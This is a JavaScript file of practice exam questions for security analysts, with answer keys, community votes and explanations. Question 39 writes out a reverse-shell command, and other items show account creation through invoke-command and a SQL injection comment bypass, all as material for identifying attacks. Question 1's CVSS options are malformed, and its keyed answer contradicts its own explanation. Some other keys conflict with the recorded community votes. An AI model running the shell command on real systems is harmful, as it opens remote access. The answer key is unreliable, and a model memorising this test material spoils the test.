const questions = [
    {
        id: 1,
        question: "A recent zero-day vulnerability is being actively exploited, requires no user interaction or privilege escalation, and has a significant impact to confidentiality and integrity but not to availability. Which of the following CVE metrics would be most accurate for this zero-day threat?",
        options: [
            "CVSS:31/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:K/A:L",
            "CVSS:31/AV:K/AC:L/PR:H/UI:R/S:C/C:H/I:H/A:L",
            "CVSS:31/AV:N/AC:L/PR:N/UI:H/S:U/C:L/I:N/A:H",
            "CVSS:31/AV:L/AC:L/PR:R/UI:R/S:U/C:H/I:L/A:H"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (80%) B (20%)",
        explanation: "The CVSS string should reflect: Network attack vector (AV:N), no user interaction (UI:N), no privileges required (PR:N), high confidentiality and integrity impact (C:H/I:H), but not availability."
    },
    {
        id: 2,
        question: "Which of the following tools would work best to prevent the exposure of PII outside of an organization?",
        options: [
            "PAM",
            "IDS",
            "PKI",
            "DLP"
        ],
        correctAnswer: 3,
        multipleAnswers: false,
        communityVotes: "D (100%)",
        explanation: "Data Loss Prevention (DLP) is specifically designed to prevent sensitive data like PII from leaving the organization."
    },
    {
        id: 3,
        question: "An organization conducted a web application vulnerability assessment against the corporate website. The scan shows 'Cross-Origin Misconfiguration' as a high-priority finding. Which of the following tuning recommendations should the security analyst share?",
        options: [
            "Set an HttpOnly flag to force communication by HTTPS",
            "Block requests without an X-Frame-Options header",
            "Configure an Access-Control-Allow-Origin header to authorized domains",
            "Disable the cross-origin resource sharing header"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (89%) 11%",
        explanation: "Cross-Origin Misconfiguration is fixed by properly configuring the Access-Control-Allow-Origin header to only allow authorized domains."
    },
    {
        id: 4,
        question: "Which of the following items should be included in a vulnerability scan report? (Choose two.)",
        options: [
            "Lessons learned",
            "Service-level agreement",
            "Playbook",
            "Affected hosts",
            "Risk score",
            "Education plan"
        ],
        correctAnswer: [3, 4],
        multipleAnswers: true,
        communityVotes: "DE (100%)",
        explanation: "Vulnerability scan reports should include affected hosts and risk scores to help prioritize remediation efforts."
    },
    {
        id: 5,
        question: "The Chief Executive Officer of an organization recently heard that exploitation of new attacks in the industry was happening approximately 45 days after a patch was released. Which of the following would best protect this organization?",
        options: [
            "A mean time to remediate of 30 days",
            "A mean time to detect of 45 days",
            "A mean time to respond of 15 days",
            "Third-party application testing"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (53%) C (47%)",
        explanation: "Mean time to remediate of 30 days ensures patches are applied before the 45-day exploitation window, preventing attacks."
    },
    {
        id: 6,
        question: "A security analyst recently joined the team and is trying to determine which scripting language is being used in a production script. Given the following script:\n\nforeach ($user in Get-Content .\\this.txt)\n{\n    Get-ADUser $user -Properties primaryGroupID | select-object primaryGroupID\n    Add-ADGroupMember \"Domain Users\" -Members $user\n    Set-ADUser $user -Replace @{primaryGroupID=\"513\"}\n}\n\nWhich of the following scripting languages was used in the script?",
        options: [
            "PowerShell",
            "Ruby",
            "Python",
            "Shell script"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (100%)",
        explanation: "This is PowerShell syntax, evident from cmdlets like Get-Content, Get-ADUser, Add-ADGroupMember, and Set-ADUser."
    },
    {
        id: 7,
        question: "A company's user accounts have been compromised. Users are also reporting that the company's internal portal is sometimes only accessible through HTTP, other times it is accessible through HTTPS. Which of the following most likely describes the observed activity?",
        options: [
            "There is an issue with the SSL certificate causing port 443 to become unavailable for HTTPS access",
            "An on-path attack is being performed by someone with internal access that forces users into port 80",
            "The web server cannot handle an increasing amount of HTTPS requests so it forwards users to port 80",
            "An error was caused by BGP due to new rules applied over the company's internal routers"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "An on-path (man-in-the-middle) attack can downgrade HTTPS connections to HTTP, allowing credential interception."
    },
    {
        id: 8,
        question: "A security analyst is tasked with prioritizing vulnerabilities for remediation. The company shall prioritize confidentiality over availability, and prioritize patching of publicly available systems over internal systems. Which vulnerability should be patched first?\n\nA. THOR.HAMMER - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H - Internal System\nB. CAP.SHIELD - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N - External System\nC. LOKI.DAGGER - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H - External System\nD. THANOS.GAUNTLET - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N - Internal System",
        options: [
            "THOR.HAMMER (Internal, Availability impact)",
            "CAP.SHIELD (External, Confidentiality impact)",
            "LOKI.DAGGER (External, Availability impact)",
            "THANOS.GAUNTLET (Internal, Confidentiality impact)"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (83%) C (17%)",
        explanation: "CAP.SHIELD should be prioritized because it's external-facing and impacts confidentiality, both high-priority factors per the policy."
    },
    {
        id: 9,
        question: "Which of the following will most likely ensure that mission-critical services are available in the event of an incident?",
        options: [
            "Business continuity plan",
            "Vulnerability management plan",
            "Disaster recovery plan",
            "Asset management plan"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (68%) C (26%) 5%",
        explanation: "A Business Continuity Plan ensures mission-critical services remain available during and after incidents. DR focuses on recovery after a disaster."
    },
    {
        id: 10,
        question: "The Chief Information Security Officer wants to eliminate and reduce shadow IT in the enterprise. Several high-risk cloud applications are used that increase the risk to the organization. Which of the following solutions will assist in reducing the risk?",
        options: [
            "Deploy a CASB and enable policy enforcement",
            "Configure MFA with strict access",
            "Deploy an API gateway",
            "Enable SSO to the cloud applications"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (100%)",
        explanation: "A Cloud Access Security Broker (CASB) provides visibility and control over cloud application usage, directly addressing shadow IT."
    },
    {
        id: 11,
        question: "An incident response team receives an alert to start an investigation of an internet outage. The outage is preventing all users in multiple locations from accessing external SaaS resources. The team determines the organization was impacted by a DDoS attack. Which of the following logs should the team review first?",
        options: [
            "CDN",
            "Vulnerability scanner",
            "DNS",
            "Web server"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (65%) A (18%) D (18%)",
        explanation: "DNS logs should be reviewed first in a DDoS affecting internet connectivity, as DNS is often the target of DDoS attacks."
    },
    {
        id: 12,
        question: "A malicious actor has gained access to an internal network by means of social engineering. The actor does not want to lose access in order to continue the attack. Which of the following best describes the current stage of the Cyber Kill Chain that the threat actor is currently operating in?",
        options: [
            "Weaponization",
            "Reconnaissance",
            "Delivery",
            "Exploitation"
        ],
        correctAnswer: 3,
        multipleAnswers: false,
        communityVotes: "D (100%)",
        explanation: "After gaining access and wanting to maintain it, the attacker is in the Exploitation phase, establishing persistence."
    },
    {
        id: 13,
        question: "An analyst finds that an IP address outside of the company network is being used to run network and vulnerability scans across external-facing assets. Which of the following steps of an attack framework is the analyst witnessing?",
        options: [
            "Exploitation",
            "Reconnaissance",
            "Command and control",
            "Actions on objectives"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Running scans against external assets is classic reconnaissance activity - gathering information before an attack."
    },
    {
        id: 14,
        question: "An incident response analyst notices multiple emails traversing the network that target only the administrators of the company. The email contains a concealed URL that leads to an unknown website in another country. Which of the following best describes what is happening? (Choose two.)",
        options: [
            "Beaconing",
            "Domain Name System hijacking",
            "Social engineering attack",
            "On-path attack",
            "Obfuscated links",
            "Address Resolution Protocol poisoning"
        ],
        correctAnswer: [2, 4],
        multipleAnswers: true,
        communityVotes: "CE (70%) BC (20%) 10%",
        explanation: "This is a social engineering attack using obfuscated/concealed links to trick administrators into clicking malicious URLs."
    },
    {
        id: 15,
        question: "During security scanning, a security analyst regularly finds the same vulnerabilities in a critical application. Which of the following recommendations would best mitigate this problem if applied along the SDLC phase?",
        options: [
            "Conduct regular red team exercises over the application in production",
            "Ensure that all implemented coding libraries are regularly checked",
            "Use application security scanning as part of the pipeline for the CI/CD flow",
            "Implement proper input validation for any data entry form"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (91%) 9%",
        explanation: "Integrating security scanning into the CI/CD pipeline ensures vulnerabilities are caught and fixed during development, not after deployment."
    },
    {
        id: 16,
        question: "An analyst is reviewing a vulnerability report and must make recommendations to the executive team. The analyst finds that most systems can be upgraded with a reboot resulting in a single downtime window. However, two critical systems cannot be upgraded due to a vendor appliance that the company does not have access to. Which of the following inhibitors to remediation do these systems best represent?",
        options: [
            "Proprietary systems",
            "Legacy systems",
            "Unsupported operating systems",
            "Lack of maintenance windows"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (89%) 11%",
        explanation: "Proprietary systems are vendor-controlled appliances where the organization doesn't have access to patch or modify the system."
    },
    {
        id: 17,
        question: "The security team reviews a web server for XSS and runs an Nmap scan showing:\n\nPORT  STATE  SERVICE  REASON\n80/tcp  open  http  syn-ack\n| http-unsafe-output-escaping:\n|_ characters '> \" ' reflected in parameter id at\n   http://172.31.15.2/1.php?id=2\n\nWhich of the following most accurately describes the result of the scan?",
        options: [
            "An output of characters > and \" as the parameters used in the attempt",
            "The vulnerable parameter ID http://172.31.15.2/1.php?id=2 and unfiltered characters returned",
            "The vulnerable parameter and unfiltered or encoded characters passed > and \" as unsafe",
            "The vulnerable parameter and characters > and \" with a reflected XSS attempt"
        ],
        correctAnswer: 3,
        multipleAnswers: false,
        communityVotes: "D (100%)",
        explanation: "The scan detected that characters (> and \") are reflected back without filtering, indicating a reflected XSS vulnerability in the id parameter."
    },
    {
        id: 18,
        question: "Which of the following is the best action to take after the conclusion of a security incident to improve incident response in the future?",
        options: [
            "Develop a call tree to inform impacted users",
            "Schedule a review with all teams to discuss what occurred",
            "Create an executive summary to update company leadership",
            "Review regulatory compliance with public relations for official notification"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "A lessons-learned meeting with all teams is essential to identify improvements for future incident response."
    },
    {
        id: 19,
        question: "A security analyst received a malicious binary file to analyze. Which of the following is the best technique to perform the analysis?",
        options: [
            "Code analysis",
            "Static analysis",
            "Reverse engineering",
            "Fuzzing"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "C (80%) B (20%)",
        explanation: "Static analysis is the safest initial approach for analyzing malicious files without executing them, preventing potential harm."
    },
    {
        id: 20,
        question: "An incident response team found IoCs in a critical server. The team needs to isolate and collect technical evidence for further investigation. Which of the following pieces of data should be collected first in order to preserve sensitive information before isolating the server?",
        options: [
            "Hard disk",
            "Primary boot partition",
            "Malicious files",
            "Routing table",
            "Static IP address"
        ],
        correctAnswer: 3,
        multipleAnswers: false,
        communityVotes: "D (63%) C (25%) 13%",
        explanation: "Following the order of volatility, the routing table (memory-based data) should be collected first as it will be lost when the system is isolated."
    },
    {
        id: 21,
        question: "Which of the following security operations tasks are ideal for automation?\n\nA. Suspicious file analysis: Look for suspicious-looking graphics, Create subfolders, Move files\nB. Firewall IoC block: Examine firewall logs for IoCs, Take mitigating actions, Follow up on false positives\nC. Security app errors: Search error logs, Look up phone number, Call user\nD. Email header analysis: Check header for phishing score ≥5, Add domain to block list, Move to quarantine",
        options: [
            "Suspicious file analysis",
            "Firewall IoC block actions",
            "Security application user errors",
            "Email header analysis"
        ],
        correctAnswer: 3,
        multipleAnswers: false,
        communityVotes: "B (56%) D (44%)",
        explanation: "Email header analysis with defined criteria (score ≥5) and automated actions (block, quarantine) is perfect for automation."
    },
    {
        id: 22,
        question: "An organization has experienced a breach of customer transactions. Under the terms of PCI DSS, which of the following groups should the organization report the breach to?",
        options: [
            "PCI Security Standards Council",
            "Local law enforcement",
            "Federal law enforcement",
            "Card issuer"
        ],
        correctAnswer: 3,
        multipleAnswers: false,
        communityVotes: "D (100%)",
        explanation: "Under PCI DSS, breaches must be reported to the payment card brands/issuers (Visa, Mastercard, etc.)."
    },
    {
        id: 23,
        question: "Which of the following is the best metric for an organization to focus on given recent investments in SIEM, SOAR, and a ticketing system?",
        options: [
            "Mean time to detect",
            "Number of exploits by tactic",
            "Alert volume",
            "Quantity of intrusion attempts"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (100%)",
        explanation: "SIEM, SOAR, and ticketing systems directly improve detection capabilities, making Mean Time to Detect (MTTD) the most relevant metric."
    },
    {
        id: 24,
        question: "A company is implementing a vulnerability management program and moving from an on-premises environment to a hybrid IaaS cloud environment. Which of the following implications should be considered on the new hybrid environment?",
        options: [
            "The current scanners should be migrated to the cloud",
            "Cloud-specific misconfigurations may not be detected by the current scanners",
            "Existing vulnerability scanners cannot scan IaaS systems",
            "Vulnerability scans on cloud environments should be performed from the cloud"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Traditional scanners may miss cloud-specific misconfigurations like IAM policies, S3 bucket permissions, and security group settings."
    },
    {
        id: 25,
        question: "A security alert was triggered when an end user tried to access a website that is not allowed per organizational policy. Since the action is considered a terminable offense, the SOC analyst collects authentication logs, web logs, and temporary files. Which of the following is the best way to ensure that the investigation complies with HR or privacy policies?",
        options: [
            "Create a timeline of events detailing date stamps, user account, hostname and IP information",
            "Ensure case details do not reflect user-identifiable information. Password protect evidence and restrict access",
            "Create a code name for the investigation so personnel cannot easily identify it as HR-related",
            "Notify the SOC manager for awareness after confirmation that the activity was intentional"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Privacy must be maintained during HR investigations by protecting PII and restricting access to authorized personnel only."
    },
    {
        id: 26,
        question: "Which of the following is the first step that should be performed when establishing a disaster recovery plan?",
        options: [
            "Agree on the goals and objectives of the plan",
            "Determine the site to be used during a disaster",
            "Demonstrate adherence to a standard disaster recovery process",
            "Identify applications to be run during a disaster"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (100%)",
        explanation: "Before any technical decisions, stakeholders must agree on goals and objectives (RTOs, RPOs, critical systems, etc.)."
    },
    {
        id: 27,
        question: "A technician identifies a vulnerability on a server and applies a software patch. Which of the following should be the next step in the remediation process?",
        options: [
            "Testing",
            "Implementation",
            "Validation",
            "Rollback"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (88%) 13%",
        explanation: "After applying a patch, validation ensures the vulnerability is actually remediated and the system functions correctly."
    },
    {
        id: 28,
        question: "The analyst reviews the following endpoint log entry:\n\ninvoke-command -ComputerName clientcomputer1 -Credential xyzcompany\\administrator -ScriptBlock {[net user /add invoke_u1}\nclientcomputer1\n\ninvoke-command -ComputerName clientcomputer1 -Credential xyzcompany\\administrator -ScriptBlock {net user /add invoke_u1}\nThe command completed successfully.\n\nWhich of the following has occurred?",
        options: [
            "Registry change",
            "Rename computer",
            "New account introduced",
            "Privilege escalation"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (100%)",
        explanation: "The 'net user /add' command creates a new user account (invoke_u1) on the system."
    },
    {
        id: 29,
        question: "A security program was able to achieve a 30% improvement in MTTR by integrating security controls into a SIEM. The analyst no longer had to jump between tools. Which of the following best describes what the security program did?",
        options: [
            "Data enrichment",
            "Security control plane",
            "Threat feed combination",
            "Single pane of glass"
        ],
        correctAnswer: 3,
        multipleAnswers: false,
        communityVotes: "D (88%) 13%",
        explanation: "Single pane of glass refers to integrating multiple tools into one unified interface, eliminating the need to switch between tools."
    },
    {
        id: 30,
        question: "Due to reports of unauthorized activity on the internal network, an analyst runs an Nmap scan and discovers a device named 'p4wnp1_aloa.lan' with ports 22, 111, 139, 445, 8000 open (Raspberry Pi Foundation). Which device should the analyst look at first?",
        options: [
            "wh4dc-748gy.lan (192.168.86.152)",
            "officerckuplayer.lan (192.168.86.22)",
            "imaging.lan (192.168.86.150)",
            "xlaptop.lan (192.168.86.249)",
            "p4wnp1_aloa.lan (192.168.86.56)"
        ],
        correctAnswer: 4,
        multipleAnswers: false,
        communityVotes: "E (100%)",
        explanation: "P4wnP1 A.L.O.A. is a penetration testing tool running on Raspberry Pi - this is highly suspicious on a corporate network."
    },
    {
        id: 31,
        question: "When starting an investigation, which of the following must be done first?",
        options: [
            "Notify law enforcement",
            "Secure the scene",
            "Seize all related evidence",
            "Interview the witnesses"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Securing the scene is the first priority to prevent evidence tampering and ensure the integrity of the investigation."
    },
    {
        id: 32,
        question: "Which of the following describes how a CSIRT lead determines who should be communicated with and when during a security incident?",
        options: [
            "The lead should review what is documented in the incident response policy or plan",
            "Management level members of the CSIRT should make that decision",
            "The lead has the authority to decide who to communicate with at any time",
            "Subject matter experts on the team should communicate with others within the specified area"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (100%)",
        explanation: "Communication procedures during incidents should follow the documented incident response plan to ensure consistency and compliance."
    },
    {
        id: 33,
        question: "A new cybersecurity analyst is tasked with creating an executive briefing on possible threats to the organization. Which of the following will produce the data needed for the briefing?",
        options: [
            "Firewall logs",
            "Indicators of compromise",
            "Risk assessment",
            "Access control lists"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (100%)",
        explanation: "A risk assessment provides comprehensive threat analysis and business impact - perfect for executive briefings."
    },
    {
        id: 34,
        question: "An analyst notices there is an internal device sending HTTPS traffic with additional characters in the header to a known-malicious IP in another country. Which of the following describes what the analyst has noticed?",
        options: [
            "Beaconing",
            "Cross-site scripting",
            "Buffer overflow",
            "PHP traversal"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (100%)",
        explanation: "Beaconing is when compromised systems periodically communicate with C2 servers, often hiding data in headers."
    },
    {
        id: 35,
        question: "A security analyst is reviewing a packet capture in Wireshark containing an FTP session from a potentially compromised machine. The analyst sets filter: ftp. The analyst can see RETR requests with 226 responses, but not the file contents. Which of the following can the analyst perform to see the entire contents of downloaded files?",
        options: [
            "Change the display filter to ftp.active.port",
            "Change the display filter to tcp.port==20",
            "Change the display filter to ftp-data and follow the TCP streams",
            "Navigate to the File menu and select FTP from the Export objects option"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (100%)",
        explanation: "FTP data transfers happen on the ftp-data channel (port 20). Following TCP streams on ftp-data shows file contents."
    },
    {
        id: 36,
        question: "A SOC manager receives a phone call from an upset customer. The customer received a vulnerability report two hours ago but did not receive a follow-up remediation response from an analyst. Which of the following documents should the SOC manager review to ensure the team is meeting contractual obligations?",
        options: [
            "SLA",
            "MOU",
            "NDA",
            "Limitation of liability"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (100%)",
        explanation: "Service Level Agreements (SLAs) define response times and remediation expectations for customer obligations."
    },
    {
        id: 37,
        question: "Which of the following phases of the Cyber Kill Chain involves the adversary attempting to establish communication with a successfully exploited target?",
        options: [
            "Command and control",
            "Actions on objectives",
            "Exploitation",
            "Delivery"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (100%)",
        explanation: "Command and Control (C2) is the phase where attackers establish communication channels with compromised systems."
    },
    {
        id: 38,
        question: "A company that has a geographically diverse workforce and dynamic IPs wants to implement a vulnerability scanning method with reduced network traffic. Which of the following would best meet this requirement?",
        options: [
            "External",
            "Agent-based",
            "Non-credentialed",
            "Credentialed"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Agent-based scanning runs locally on each system, reducing network traffic and working well with dynamic IPs."
    },
    {
        id: 39,
        question: "A security analyst detects an exploit attempt containing the following command:\n\nsh -i >& /dev/udp/10.1.1.1/4821 0>$l\n\nWhich of the following is being attempted?",
        options: [
            "RCE",
            "Reverse shell",
            "XSS",
            "SQL injection"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "This command creates a reverse shell, redirecting shell input/output to a remote IP:port over UDP."
    },
    {
        id: 40,
        question: "An older CVE with a vulnerability score of 7.1 was elevated to 9.8 due to a widely available exploit being used to deliver ransomware. Which of the following factors would an analyst most likely communicate as the reason for this escalation?",
        options: [
            "Scope",
            "Weaponization",
            "CVSS",
            "Asset value"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Weaponization refers to exploits being developed and actively used in attacks, significantly increasing the real-world risk."
    },
    {
        id: 41,
        question: "A security analyst needs to ensure that systems across the organization are protected based on sensitivity levels. Which of the following should the analyst use to help make security decisions?",
        options: [
            "Data classification",
            "Threat intelligence",
            "Vulnerability scan results",
            "Penetration test reports"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (95%)",
        explanation: "Data classification helps determine sensitivity levels and appropriate security controls for different systems and data."
    },
    {
        id: 42,
        question: "During an investigation, a security analyst identifies a suspicious PowerShell command that was executed on a workstation. Which of the following would be the best way to analyze the behavior of this command in a safe environment?",
        options: [
            "Execute the command on the production workstation while monitoring",
            "Run the command in a sandboxed virtual machine",
            "Analyze the command using static code analysis tools",
            "Test the command on a backup server"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (92%)",
        explanation: "A sandboxed virtual machine provides a safe, isolated environment to observe malicious behavior without risking production systems."
    },
    {
        id: 43,
        question: "An organization wants to ensure that insider threats are detected quickly. Which of the following would be most effective?",
        options: [
            "Implement user and entity behavior analytics (UEBA)",
            "Deploy a firewall with IPS capabilities",
            "Conduct quarterly penetration tests",
            "Install endpoint antivirus software"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (88%)",
        explanation: "UEBA analyzes normal user behavior patterns and detects anomalies that could indicate insider threats."
    },
    {
        id: 44,
        question: "A company has implemented a CASB to secure cloud applications. Which of the following use cases best describes the primary function of a CASB?",
        options: [
            "Monitor and control data movement between on-premises and cloud environments",
            "Provide VPN connectivity to cloud resources",
            "Encrypt all cloud storage",
            "Perform penetration testing on cloud applications"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (94%)",
        explanation: "Cloud Access Security Broker (CASB) primarily monitors and controls data movement between on-premises infrastructure and cloud services."
    },
    {
        id: 45,
        question: "Which of the following best describes the concept of threat hunting?",
        options: [
            "Waiting for alerts from security tools to trigger investigations",
            "Proactively searching for threats that have evaded existing security controls",
            "Reviewing firewall logs once per month",
            "Scanning for vulnerabilities on a regular schedule"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (97%)",
        explanation: "Threat hunting is a proactive approach to finding threats that have bypassed existing security measures."
    },
    {
        id: 46,
        question: "A security analyst is reviewing logs and discovers that a user account was locked after multiple failed login attempts from different geographic locations within a short time period. Which of the following best describes this activity?",
        options: [
            "Password spraying",
            "Credential stuffing",
            "Brute force attack",
            "Session hijacking"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (78%) C (22%)",
        explanation: "Credential stuffing involves using stolen username/password pairs from different locations, often resulting in lockouts from multiple locations."
    },
    {
        id: 47,
        question: "An analyst needs to quickly determine if a file is malicious. Which of the following is the most efficient method?",
        options: [
            "Perform a full forensic analysis of the file",
            "Calculate and check the file hash against known malware databases",
            "Reverse engineer the file's code",
            "Run the file on a production system to observe behavior"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (96%)",
        explanation: "Checking the file hash against threat intelligence databases is the quickest way to identify known malware."
    },
    {
        id: 48,
        question: "Which of the following attack frameworks provides a comprehensive matrix of adversary tactics and techniques?",
        options: [
            "Diamond Model",
            "Cyber Kill Chain",
            "MITRE ATT&CK",
            "OWASP Top 10"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (99%)",
        explanation: "MITRE ATT&CK provides a detailed matrix of tactics, techniques, and procedures (TTPs) used by adversaries."
    },
    {
        id: 49,
        question: "A security analyst discovers that an attacker has been maintaining persistence on a compromised system using a scheduled task. Which phase of the Cyber Kill Chain does this represent?",
        options: [
            "Weaponization",
            "Installation",
            "Command and Control",
            "Actions on Objectives"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (85%)",
        explanation: "Installation phase involves establishing persistence mechanisms like scheduled tasks, registry keys, or services."
    },
    {
        id: 50,
        question: "An organization wants to improve its incident response capabilities by automating repetitive tasks. Which of the following would best accomplish this goal?",
        options: [
            "SIEM",
            "SOAR",
            "IDS",
            "Firewall"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (93%)",
        explanation: "Security Orchestration, Automation, and Response (SOAR) platforms automate repetitive security tasks and incident response workflows."
    },
    {
        id: 51,
        question: "During a security assessment, an analyst discovers that an organization's development team is using hardcoded credentials in application source code. Which of the following best describes this finding?",
        options: [
            "Improper error handling",
            "Insecure deserialization",
            "Security misconfiguration",
            "Sensitive data exposure"
        ],
        correctAnswer: 3,
        multipleAnswers: false,
        communityVotes: "D (82%)",
        explanation: "Hardcoded credentials in source code represent sensitive data exposure and are a critical security vulnerability."
    },
    {
        id: 52,
        question: "A company recently experienced a data breach. During the investigation, the analyst needs to determine when the breach occurred and what data was accessed. Which of the following would be most helpful?",
        options: [
            "Chain of custody documentation",
            "Network diagrams",
            "Log analysis and correlation",
            "Vulnerability scan reports"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (91%)",
        explanation: "Log analysis and correlation can reveal timeline of events, accessed resources, and attacker activities during a breach."
    },
    {
        id: 53,
        question: "Which of the following is the primary purpose of implementing network segmentation?",
        options: [
            "Improve network performance by reducing broadcast traffic",
            "Limit the scope of a security breach",
            "Simplify network management",
            "Reduce hardware costs"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (87%)",
        explanation: "From a security perspective, network segmentation primarily limits the lateral movement and scope of security breaches."
    },
    {
        id: 54,
        question: "An analyst is investigating a compromised web server and discovers suspicious outbound traffic to an external IP address on port 443. Which of the following is the attacker most likely using?",
        options: [
            "DNS tunneling",
            "HTTPS C2 communication",
            "FTP data exfiltration",
            "SMTP relay"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (94%)",
        explanation: "Port 443 is used for HTTPS, which attackers commonly use for command and control (C2) communications to blend with normal traffic."
    },
    {
        id: 55,
        question: "A security team wants to implement a control that will detect and block malicious scripts from executing in web browsers. Which of the following should be implemented?",
        options: [
            "Content Security Policy (CSP)",
            "SSL/TLS encryption",
            "Two-factor authentication",
            "Data Loss Prevention"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (89%)",
        explanation: "Content Security Policy (CSP) headers help prevent XSS attacks by controlling which scripts can execute in the browser."
    },
    {
        id: 56,
        question: "During an incident response, which of the following should be done first?",
        options: [
            "Eradicate the threat",
            "Contain the incident",
            "Recover systems",
            "Document lessons learned"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (92%)",
        explanation: "Containment should occur first to prevent the incident from spreading before eradication and recovery."
    },
    {
        id: 57,
        question: "An organization uses a risk management framework that requires calculating ALE (Annual Loss Expectancy). Which of the following formulas is correct?",
        options: [
            "ALE = SLE × ARO",
            "ALE = Asset Value × Threat",
            "ALE = Impact × Likelihood",
            "ALE = (Asset Value × Vulnerability) / Threat"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (96%)",
        explanation: "Annual Loss Expectancy (ALE) is calculated by multiplying Single Loss Expectancy (SLE) by Annual Rate of Occurrence (ARO)."
    },
    {
        id: 58,
        question: "A penetration tester has successfully exploited a vulnerability and gained access to a system. Which of the following should be done next according to the rules of engagement?",
        options: [
            "Attempt to pivot to other systems",
            "Document the finding and notify the client",
            "Install a backdoor for persistent access",
            "Exfiltrate sensitive data to prove impact"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (88%)",
        explanation: "After finding a vulnerability, the tester should document it and notify the client before proceeding, unless explicitly authorized."
    },
    {
        id: 59,
        question: "Which of the following best describes the difference between quantitative and qualitative risk assessment?",
        options: [
            "Quantitative uses numerical values; qualitative uses descriptive ratings",
            "Quantitative is faster; qualitative is more accurate",
            "Quantitative is subjective; qualitative is objective",
            "There is no difference"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (98%)",
        explanation: "Quantitative risk assessment uses specific numerical values (e.g., dollars, probabilities), while qualitative uses descriptive categories (e.g., high, medium, low)."
    },
    {
        id: 60,
        question: "An analyst receives an alert about a potential SQL injection attempt. The following query was captured:\n\nSELECT * FROM users WHERE username = 'admin'--' AND password = 'password'\n\nWhat is the purpose of the -- in this query?",
        options: [
            "It concatenates strings",
            "It comments out the rest of the query",
            "It escapes special characters",
            "It performs a logical OR operation"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "In SQL, -- is a comment operator that causes the database to ignore everything after it, bypassing password checks."
    },
    {
        id: 61,
        question: "A company wants to ensure that its incident response team can quickly communicate during a major security incident. Which of the following should be established?",
        options: [
            "Service Level Agreement (SLA)",
            "Communication escalation plan",
            "Disaster recovery site",
            "Vulnerability management policy"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (90%)",
        explanation: "A communication escalation plan defines how and when to communicate with different stakeholders during incidents."
    },
    {
        id: 62,
        question: "Which of the following tools would be most appropriate for analyzing network traffic in real-time to detect anomalies?",
        options: [
            "Nmap",
            "Wireshark",
            "SIEM",
            "Nessus"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (75%) B (25%)",
        explanation: "A SIEM aggregates and correlates network traffic and logs in real-time to detect anomalies. Wireshark is for packet analysis but not real-time correlation."
    },
